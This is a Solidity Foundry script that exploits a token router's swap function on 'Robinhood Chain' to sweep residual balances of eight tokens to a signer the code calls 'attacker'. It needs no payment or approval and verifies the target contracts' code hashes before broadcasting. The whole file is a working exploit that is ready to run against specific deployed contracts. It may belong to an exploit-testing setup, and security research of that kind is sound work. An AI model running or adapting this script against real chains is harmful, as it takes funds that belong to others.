// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envUint(string calldata name) external returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IKyoRouter {
    function swap(address logic, address srcToken, address dstToken, uint256 maxAmountIn, uint256 minAmountOut, bytes calldata program)
        external payable returns (uint256 amountIn, uint256 amountOut);
}

/// Robinhood Chain (4663) Kyo Ag Router.swap residual sweep.
/// Program = concat(0x00 || tokenAddress) for each of the 8 residual tokens.
/// No value/approval/signature needed. Default script DRY-RUN only unless
/// broadcast is explicitly invoked by submit.sh with CONFIRM_BROADCAST=YES.
contract KyoSweepScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ROUTER = 0xF9F3E372fC38260034a5811b41F831f1e052Afb4;
    address constant LOGIC = 0x327E6a9C4dcFD787a4238F3D605555bfF54C36a2;
    address constant NATIVE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    bytes32 constant ROUTER_HASH = 0x7e1355c602aae6821f5f65bf24b1b20c1449ea33908ad7b5def26855c8ac0337;
    bytes32 constant LOGIC_HASH = 0xd03efeb472e34064a565ea57cb4756a9b7a5b75eb1b833be50e87d617f61b416;

    function run() external returns (uint256 amountIn, uint256 amountOut) {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        require(ROUTER.codehash == ROUTER_HASH, "router codehash changed");
        require(LOGIC.codehash == LOGIC_HASH, "logic codehash changed");

        address[8] memory tokens = [
            0x51Ba8B360feE0C88bbe4fA613aA07A85086dab28,
            0x7D5AfaBD12a30eC1e213BBcEfaCeD2ffbdE56948,
            0xEf1645a18673B5e5374377ea28a784452b4DaC70,
            0x15b36A51a52aFEDa7c82cE81C67B2f930F9e9130,
            0x0EF3fcCbC4C73BE8BB14411cFe801df141e309C0,
            0xa39d86CE85CaE7549dA7c8f9A59FC6D7148C7eFb,
            0xDFbB3961e4fb060eCE169811d8881591D6A9a5aE,
            0xA1e87F506118AD30D6A35102c6C1226A4830Dd52
        ];
        bytes memory program;
        for (uint256 i = 0; i < 8; i++) {
            program = abi.encodePacked(program, bytes1(0x00), tokens[i]);
        }

        vm.startBroadcast(pk);
        (amountIn, amountOut) = IKyoRouter(ROUTER).swap(LOGIC, NATIVE, tokens[0], 0, 0, program);
        vm.stopBroadcast();
        require(amountIn == 0, "unexpected amountIn");
        require(amountOut > 0, "no residual swept");
        require(attacker != address(0), "zero attacker");
    }
}
